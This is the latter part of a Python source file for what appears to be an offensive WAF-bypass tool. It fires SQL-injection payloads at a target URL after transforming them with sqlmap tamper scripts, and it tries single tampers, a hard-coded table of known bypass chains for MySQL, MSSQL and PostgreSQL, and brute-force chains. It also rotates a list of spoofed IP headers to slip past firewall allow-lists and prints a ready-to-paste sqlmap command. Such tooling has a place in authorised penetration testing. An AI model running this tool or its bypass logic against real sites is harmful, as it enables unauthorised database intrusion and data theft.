                        warn(f'return HTTP error code: "{code}" for tamper '
                             f'"{name}"{htag}{extra}')
                if stop:
                    break
                _submit_next()
    finally:
        for future in pending:
            future.cancel()
        pool.shutdown(wait=True, cancel_futures=True)
        _prog_done()

    if header_scores:
        best_header = header_scores.most_common(1)[0][0]

    info2(f"done.  tested {total} tamper(s), {len(found)} potential match(es) found.")
    return found, effective, found_details, best_header


# ---------------------------------------------------------------------------
# Manual concatenation
# ---------------------------------------------------------------------------

def _run_concat(kwargs, requester, tampers, baseline):
    concat_names = [x.strip() for x in kwargs["concat"].split(",")]
    info2("tamper concatenation: %s" % ",".join(concat_names))

    selected = []
    for t in tampers:
        if _tamper_short_name(t) in concat_names:
            selected.append(t)

    p = kwargs["payload"]
    for t in selected:
        p = str(t(p)).replace("\\u", "\\\\u")

    if p == kwargs["payload"]:
        warn2("concatenated payload produced no change")
        return

    if kwargs.get("verbose"):
        payload_msg(p)

    inj = ParamsInjector(kwargs["url"], p, kwargs["data"], kwargs.get("headers"))
    results = _send_all(kwargs, requester, inj.inject())
    resp = None
    for r in results:
        if _is_success(r, kwargs, baseline):
            resp = r
            break
    if resp is None:
        resp = results[0] if results else None
    code = resp.code if resp else 200

    if _is_success(resp, kwargs, baseline):
        diff = _diff_summary(baseline, resp)
        ipt = getattr(resp, "inject_point", None)
        itag = f" via {ipt}" if ipt else ""
        info(f'return HTTP code "{code}", a potential tamper is found: '
             f'"{kwargs["concat"]}"{itag}')
        if diff and kwargs.get("verbose"):
            info2(f"  diff: {diff}")
    else:
        warn(f'return HTTP code: "{code}"')


# ---------------------------------------------------------------------------
# Known working combinations (tried before brute-force auto-combine)
# ---------------------------------------------------------------------------

_KNOWN_COMBOS = [
    # General (works on most WAFs)
    ("space2comment,randomcomments", "general"),
    ("space2comment,between", "general"),
    ("space2comment,equaltolike", "general"),
    ("charencode,space2comment", "general"),
    ("charunicodeencode,space2comment", "general"),
    ("space2comment,commentbeforeparentheses", "general"),
    ("randomcomments,between", "general"),
    ("space2randomblank,randomcomments", "general"),
    ("percentage,space2comment", "general"),
    ("lowercase,space2comment", "general"),
    # MySQL
    ("space2comment,versionedkeywords", "mysql"),
    ("space2comment,versionedmorekeywords", "mysql"),
    ("space2hash,versionedkeywords", "mysql"),
    ("space2mysqlblank,versionedkeywords", "mysql"),
    ("space2comment,modsecurityversioned", "mysql"),
    ("equaltolike,space2comment,versionedkeywords", "mysql"),
    ("space2comment,versionedkeywords,between", "mysql"),
    # MSSQL
    ("space2mssqlblank,between", "mssql"),
    ("space2comment,space2mssqlblank", "mssql"),
    ("space2mssqlblank,equaltolike", "mssql"),
    # PostgreSQL
    ("space2comment,postgresql_dollarquote", "postgresql"),
    ("space2comment,postgresql_substring2leftright", "postgresql"),
]

# Common WAF-bypass headers (some WAFs whitelist internal IPs)
_WAF_BYPASS_HEADERS = {
    "Base-Url": "127.0.0.1",
    "Client-IP": "127.0.0.1",
    "Http-Url": "127.0.0.1",
    "Proxy-Host": "127.0.0.1",
    "Proxy-Url": "127.0.0.1",
    "Real-Ip": "127.0.0.1",
    "Redirect": "127.0.0.1",
    "Referer": "127.0.0.1",
    "Referrer": "127.0.0.1",
    "Request-Uri": "127.0.0.1",
    "Uri": "127.0.0.1",
    "Url": "127.0.0.1",
    "X-Client-IP": "127.0.0.1",
    "X-Custom-IP-Authorization": "127.0.0.1",
    "X-Forward-For": "127.0.0.1",
    "X-Forwarded": "127.0.0.1",
    "X-Forwarded-By": "127.0.0.1",
    "X-Forwarded-For": "127.0.0.1",
    "X-Forwarded-For-Original": "127.0.0.1",
    "X-Forwarded-Host": "127.0.0.1",
    "X-Forwarded-Port": "443",
    "X-Forwarded-Scheme": "https",
    "X-Forwarded-Server": "127.0.0.1",
    "X-Host": "127.0.0.1",
    "X-Http-Destinationurl": "127.0.0.1",
    "X-Http-Host-Override": "127.0.0.1",
    "X-Original-Remote-Addr": "127.0.0.1",
    "X-Original-Url": "127.0.0.1",
    "X-Originating-IP": "127.0.0.1",
    "X-Proxy-Url": "127.0.0.1",
    "X-Real-Ip": "127.0.0.1",
    "X-Remote-Addr": "127.0.0.1",
    "X-Remote-IP": "127.0.0.1",
    "X-Rewrite-Url": "127.0.0.1",
    "X-True-IP": "127.0.0.1",
    "True-Client-IP": "127.0.0.1",
    "CF-Connecting-IP": "127.0.0.1",
}


def _test_known_combos(kwargs, requester, tampers, baseline, header=None):
    """Try pre-defined tamper chains before expensive auto-combination."""
    dbms = kwargs.get("dbms", "general")
    original = kwargs["payload"]
    tamper_map = {_tamper_short_name(t): t for t in tampers}

    for combo_str, combo_dbms in _KNOWN_COMBOS:
        if combo_dbms != "general" and combo_dbms != dbms:
            continue
        names = combo_str.split(",")
        chain = []
        for name in names:
            if name in tamper_map:
                chain.append(tamper_map[name])
        if len(chain) != len(names):
            continue

        p = original
        for t in chain:
            try:
                p = str(t(p)).replace("\\u", "\\\\u")
            except Exception:
                _record_error("known combination")
                p = None
                break
        if p is None or p == original:
            continue

        inj = ParamsInjector(kwargs["url"], p, kwargs["data"], kwargs.get("headers"))
        injected = inj.inject()

        try:
            results = _send_all(kwargs, requester, injected, rotate=header)
            for resp in results:
                if resp and _is_success(resp, kwargs, baseline):
                    diff = _diff_summary(baseline, resp)
                    ipt = getattr(resp, "inject_point", None)
                    itag = f" via {ipt}" if ipt else ""
                    hdr = getattr(resp, "waf_header", None)
                    htag = f" (header: {hdr})" if hdr else ""
                    info(f'return HTTP code "{resp.code}", known combo found: '
                         f'"{combo_str}"{itag}{htag}')
                    if diff and kwargs.get("verbose"):
                        info2(f"  diff: {diff}")
                    return combo_str
        except Exception:
            _record_error("known combination request")
            continue

    return None


# ---------------------------------------------------------------------------
# Auto-combination
# ---------------------------------------------------------------------------

def _auto_combine(kwargs, requester, effective_tampers, baseline, header=None):
    """Try chaining tampers at increasing depths until a 200 is found.

    Starts with pairs (depth=2), then triples (depth=3), up to *max_depth*.
    *header* (if set) is a WAF-bypass header reused for every combo.
    """
    max_depth = kwargs.get("max_depth", 3)
    if max_depth < 2:
        return None

    original = kwargs["payload"]
    kwargs["baseline"] = baseline
    effective = sorted(effective_tampers, key=_tamper_priority, reverse=True)
    total = len(effective)

    if total < 2:
        warn2("not enough effective tampers to combine (need >= 2)")
        return None

    htag = f", header={header}" if header else ""
    info2(f"auto-combination: {total} effective tamper(s), max-chain depth "
          f"{max_depth}{htag}")

    for depth in range(2, max_depth + 1):
        total_combinations = math.comb(total, depth) if depth <= total else 0
        if not total_combinations:
            continue
        combo_count = min(total_combinations, kwargs.get("max_combinations", 10000))
        if combo_count < total_combinations:
            warn2(
                f"depth {depth} — limiting {total_combinations} combination(s) "
                f"to {combo_count} (--max-combinations)"
            )
        info2(f"depth {depth} — {combo_count} combination(s) — searching...")

        done = [0]
        lock = threading.Lock()
        _prog_start(combo_count)

        def _combo_tick(combo):
            global _prog_line
            with lock:
                done[0] += 1
                pct = done[0] / combo_count * 100 if combo_count else 0
                bar = "█" * int(pct / 5) + "░" * (20 - int(pct / 5))
                combo_name = ",".join(_tamper_short_name(t) for t in combo)
                line = (f"  [{done[0]:>4}/{combo_count}] {bar} {pct:5.1f}%  "
                        f"depth={depth}  {combo_name}")
                with _prog_lock:
                    _prog_line = line
                    sys.stderr.write("\r" + line)
                    sys.stderr.flush()

        combos = itertools.islice(itertools.combinations(effective, depth), combo_count)
        pool = ThreadPoolExecutor(max_workers=kwargs.get("threads", 5))
        pending = {}
        found_result = None

        def _submit_next():
            try:
                combo = next(combos)
            except StopIteration:
                return False
            pending[pool.submit(
                _test_combo, combo, original, kwargs, requester, header,
            )] = combo
            return True

        try:
            worker_limit = max(1, kwargs.get("threads", 5)) * 2
            for _ in range(min(worker_limit, combo_count)):
                _submit_next()

            while pending and found_result is None:
                completed, _ = wait(tuple(pending), return_when=FIRST_COMPLETED)
                for future in completed:
                    combo = pending.pop(future)
                    result = None
                    try:
                        result = future.result()
                    except Exception:
                        _record_error("combination worker")
                    _combo_tick(combo)
                    if result and result[0]:
                        found_result = (combo, result)
                        break
                    if result and kwargs.get("verbose"):
                        _, code, _, resp = result
                        if _blocked(code):
                            combo_name = ",".join(_tamper_short_name(t) for t in combo)
                            diff = _diff_summary(baseline, resp)
                            extra = f"  diff: {diff}" if diff else ""
                            warn(
                                f'return HTTP error code: "{code}" for tamper '
                                f'"{combo_name}" (depth {depth}){extra}'
                            )
                    _submit_next()
        finally:
            for future in pending:
                future.cancel()
            pool.shutdown(wait=True, cancel_futures=True)
            _prog_done()

        if found_result:
            combo, result = found_result
            names = [_tamper_short_name(t) for t in combo]
            combo_name = ",".join(names)
            _, code, _, resp = result
            diff = _diff_summary(baseline, resp)
            ipt = getattr(resp, "inject_point", None)
            itag = f" via {ipt}" if ipt else ""
            hdr = getattr(resp, "waf_header", None)
            htag = f" (header: {hdr})" if hdr else ""
            info(f'return HTTP code "{code}", potential combo found: '
                 f'"{combo_name}"{itag}{htag}')
            if diff and kwargs.get("verbose"):
                info2(f"  diff: {diff}")
            return combo_name

        info2(f"depth {depth} — no bypass found")

    warn2("auto-combination exhausted — no bypass found")
    return None


def _test_combo(combo, original, kwargs, requester, header=None):
    """Chain a tuple of tamper callables and test against the target.

    Returns (is_success, http_code, modified_payload, HTTPResponse), or None when
    no response is available.
    """
    p = original
    for t in combo:
        try:
            p = str(t(p)).replace("\\u", "\\\\u")
        except Exception:
            _record_error("combination transform")
            return None

    if p == original:
        return None

    inj = ParamsInjector(kwargs["url"], p, kwargs["data"], kwargs.get("headers"))
    injected = inj.inject()

    try:
        results = _send_all(kwargs, requester, injected, rotate=header)
        response = None
        for resp in results:
            if not resp:
                continue
            if _is_success(resp, kwargs, kwargs.get("baseline")):
                return True, resp.code, p, resp
            if response is None:
                response = resp
        if response is not None:
            return False, response.code, p, response
    except Exception:
        _record_error("combination request")
        pass
    return None


def _dry_run(kwargs, tampers, payloads):
    """Render transformed requests without performing any network I/O."""
    info2("dry-run enabled — no requests will be sent")
    for payload_index, payload in enumerate(payloads, 1):
        kwargs["payload"] = payload
        for tamper_func in sorted(tampers, key=_tamper_priority, reverse=True):
            name = _tamper_short_name(tamper_func)
            try:
                modified = str(tamper_func(payload)).replace("\\u", "\\\\u")
            except Exception:
                _record_error("tamper transform")
                continue
            if modified == payload:
                continue
            injected = ParamsInjector(
                kwargs["url"], modified, kwargs["data"], kwargs.get("headers")
            ).inject()
            for url in injected.get("get", []):
                print(f"DRY-RUN payload={payload_index} tamper={name} GET {url}")
            for body in injected.get("post", []):
                print(f"DRY-RUN payload={payload_index} tamper={name} POST {body}")
            if injected.get("h_injected"):
                print(f"DRY-RUN payload={payload_index} tamper={name} headers-injected")


def _ncr(n, r):
    if r < 0 or r > n:
        return 0
    return math.comb(n, r) if hasattr(math, "comb") else \
        math.factorial(n) // (math.factorial(r) * math.factorial(n - r))


# ---------------------------------------------------------------------------
# Output writer
# ---------------------------------------------------------------------------

def _save_results(path, payload, found, combo, output_format=None, injections=None):
    """Save one result, using JSON or JSON Lines according to the format."""
    entry = {
        "timestamp": _ts(),
        "payload": payload,
        "tampers": found,
        "combo": combo,
    }
    if injections:
        entry["injection"] = injections
    output_path = Path(path)
    fmt = output_format or ("json" if output_path.suffix.lower() == ".json" else "jsonl")

    if fmt == "jsonl":
        with output_path.open("a", encoding="utf-8") as fh:
            fh.write(_json.dumps(entry) + "\n")
        info2(f"results appended to {path} (jsonl)")
        return

    records = []
    if output_path.exists() and output_path.stat().st_size:
        try:
            with output_path.open(encoding="utf-8") as fh:
                existing = _json.load(fh)
            records = existing if isinstance(existing, list) else [existing]
        except (OSError, ValueError) as exc:
            _record_error("output read")
            warn(f"could not read existing JSON output: {exc}")
            return
    records.append(entry)

    output_path.parent.mkdir(parents=True, exist_ok=True)
    temp_name = None
    try:
        with tempfile.NamedTemporaryFile(
            "w", encoding="utf-8", dir=output_path.parent,
            prefix=f".{output_path.name}.", suffix=".tmp", delete=False,
        ) as fh:
            temp_name = fh.name
            _json.dump(records, fh, indent=2)
            fh.write("\n")
        os.replace(temp_name, output_path)
    finally:
        if temp_name and os.path.exists(temp_name):
            os.unlink(temp_name)
    info2(f"results saved to {path} (json)")


def _sqlmap_hint(kwargs, found, combo, injections):
    """Build a copy-paste sqlmap command from the winning tampers."""
    names = list(found)
    if combo and combo not in names:
        names.append(combo)
    if not names:
        return None

    url = kwargs["url"]
    parts = [f'python sqlmap.py -u "{url}"']
    if kwargs.get("method") == "POST" and kwargs.get("data"):
        parts.append(f'-D "{kwargs["data"]}"')
    parts.append(f'--tamper="{",".join(names)}"')
    if kwargs.get("dbms") and kwargs.get("dbms") != "general":
        parts.append(f"--dbms={kwargs['dbms']}")
    cmd = " ".join(parts)

    points = sorted({
        info.get("injection")
        for info in injections.values()
        if info and info.get("injection")
    })
    if points:
        cmd += f"    # worked via: {', '.join(points)}"
    return cmd


# ---------------------------------------------------------------------------
# Entry point
# ---------------------------------------------------------------------------

def main():
    parser = make_parser()
    args = parser.parse_args()

    if args.get_tampers:
        banner()
        _print_tamper_table(load_tampers("all"))
        sys.exit(0)

    if args.list_waf:
        banner()
        wafs = load_waf_detectors()
        print(f"\n  {len(wafs)} WAF detectors available:\n")
        for w in sorted(wafs, key=lambda f: f.__name__):
            doc = (w.__doc__ or "").strip()
            print(f"  {w.__name__:<35} {doc}")
        sys.exit(0)

    if not args.url:
        parser.print_help()
        sys.exit(1)
    if not args.payload:
        warn2("Please set a payload with -p/--payload (or -p @file.txt)", 1)
    if args.threads < 1:
        warn2("--threads must be at least 1", 1)
    if args.max_depth < 1:
        warn2("--max-depth must be at least 1", 1)
    if args.max_combinations < 1:
        warn2("--max-combinations must be at least 1", 1)

    # Load payload(s)
    payloads = load_payloads(args.payload)

    # normalise kwargs
    agent = args.agent or (random_agent() if args.random_agent else DEFAULT_AGENT)
    headers = parse_headers(args.headers)
    rotate_headers = {}
    sweep_headers = []

    if args.waf_headers or args.waf_headers_all:
        for hdr, val in _WAF_BYPASS_HEADERS.items():
            if hdr not in headers:
                rotate_headers[hdr] = val
        if args.waf_headers_all:
            sweep_headers = list(rotate_headers.keys())
            info2(f"testing {len(sweep_headers)} WAF-bypass headers against every tamper")
        if args.waf_headers:
            info2(f"rotating {len(rotate_headers)} WAF-bypass headers (one per request)")

    kwargs = {
        "url": args.url,
        "payload": "",          # set per-payload below
        "dbms": args.dbms.lower(),
        "method": args.method.upper(),
        "data": args.data,
        "concat": args.concat,
        "headers": headers,
        "agent": agent,
        "cookie": args.cookie,
        "proxy": args.proxy,
        "socks5": args.socks5,
        "timeout": args.timeout,
        "delay": args.delay,
        "allow-redirect": args.allow_redirect,
        "verbose": args.verbose,
        "threads": args.threads,
        "auto_combine": args.auto_combine,
        "max_depth": args.max_depth,
        "verify_ssl": not args.insecure,
        "success_regex": args.success_regex,
        "failure_regex": args.failure_regex,
        "waf_headers": args.waf_headers,
        "skip_known_combos": args.skip_known_combos,
        "output": args.output,
        "output_format": args.output_format,
        "max_combinations": args.max_combinations,
        "stop_on_first": args.stop_on_first,
        "dry_run": args.dry_run,
    }

    banner(blank=True)
    print(f"[*] Starting at {_ts()}\n")

    requester = Requester(
        agent=kwargs["agent"],
        cookie=kwargs["cookie"],
        proxy=kwargs["proxy"],
        socks5=kwargs["socks5"],
        timeout=kwargs["timeout"],
        delay=kwargs["delay"],
        allow_redirect=kwargs["allow-redirect"],
        verify_ssl=kwargs.get("verify_ssl", False),
        extra_headers=headers,
        rotate_headers=rotate_headers,
        session=args.session,
        fetch_tokens=args.fetch_tokens,
    )

    # Load tampers once
    info2("loading tampers...")
    tampers = load_tampers(kwargs["dbms"])
    if not tampers:
        warn2(f'{kwargs["dbms"].upper()} tampers not found.. loading generic tampers..')
        tampers = load_tampers("general")
    if not tampers:
        warn2("no tampers available", 1)

    if kwargs.get("dry_run"):
        _dry_run(kwargs, tampers, payloads)
        _print_error_summary()
        return

    # 0 — Establish session (cookies/tokens) if requested
    if args.session or args.fetch_tokens:
        _session_warmup(requester, kwargs["url"])

    # 0 — Warmup baseline
    baseline = _baseline_warmup(kwargs, requester)

    all_found = {}
    all_combo = None
    found_details = {}
    combined_found = []
    combined_details = {}

    for idx, payload in enumerate(payloads):
        if len(payloads) > 1:
            info2(f"payload [{idx + 1}/{len(payloads)}]: {payload[:60]}{'...' if len(payload) > 60 else ''}")
        kwargs["payload"] = payload

        # 0 — Re-establish baseline/session if the target throttled or rejected us
        baseline = _refresh_baseline_if_needed(kwargs, requester, baseline)
        _refresh_session_if_stale(kwargs, requester)

        # 1 — Check if the payload itself is blocked
        info2("checking if the payload is blocked by some kind of WAF/IDS/IPS..")
        code = test_payload(kwargs, requester)
        if _blocked(code):
            warn2(f'return HTTP error code "{code}", the target appears protected')
            info2("using WAF scripts to detect backend WAF/IPS/IDS protection")
            _probe_waf(kwargs, requester)
        else:
            info(f'return HTTP code "{code}", the payload not blocked by any WAF/IDS/IPS..', 1)

        # 2 — Try tampers
        info2("trying with SQLMap tampers...")

        if kwargs["concat"]:
            _run_concat(kwargs, requester, tampers, baseline)
            found = []
            found_details = {}
            all_combo = None
        else:
            found, effective, found_details, best_header = _run_tampers_parallel(
                kwargs, requester, tampers, baseline,
                sweep_headers=sweep_headers or None,
                stop_on_first=kwargs.get("stop_on_first", False),
            )
            combo = None
            if not found and kwargs.get("auto_combine") and kwargs.get("max_depth", 3) >= 2:
                baseline = _refresh_baseline_if_needed(kwargs, requester, baseline)
                _refresh_session_if_stale(kwargs, requester)
                if not kwargs.get("skip_known_combos"):
                    info2("no single tamper bypassed — trying known combinations...")
                    combo = _test_known_combos(
                        kwargs, requester, tampers, baseline, header=best_header,
                    )
                if not combo:
                    info2("no known combo bypassed — starting auto-combination...")
                    combo = _auto_combine(
                        kwargs, requester, effective, baseline, header=best_header,
                    )
                all_combo = combo

        all_found[payload] = found
        for name in found:
            if name not in combined_found:
                combined_found.append(name)
        combined_details.update(found_details)

        # 3 — Write output
        if kwargs.get("output") and (found or all_combo):
            _save_results(
                kwargs["output"], payload, found, all_combo,
                kwargs.get("output_format"), injections=found_details,
            )

    # Summary
    total_found = sum(len(v) for v in all_found.values())
    if len(payloads) > 1:
        info2(f"summary: {total_found} tamper(s) found across {len(payloads)} payload(s)")

    hint = _sqlmap_hint(kwargs, combined_found, all_combo, combined_details)
    if hint:
        print("\n  suggested sqlmap command:\n")
        print(f"  {hint}\n")
    _print_error_summary()


def _print_tamper_table(tampers):
    rows = []
    for t in tampers:
        name = t.__name__
        parts = name.split("_", 1)
        if len(parts) == 2:
            rows.append(parts)
        else:
            rows.append([parts[0], _tamper_short_name(t)])
    try:
        from humanfriendly.tables import format_pretty_table as pretty
        print(pretty(rows, ["dbms", "tamper"]))
    except ImportError:
        for row in rows:
            print(f"  {row[0]:<15} {row[1]}")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        _prog_done()
        _print_error_summary()
        warn("User quit!", 1)
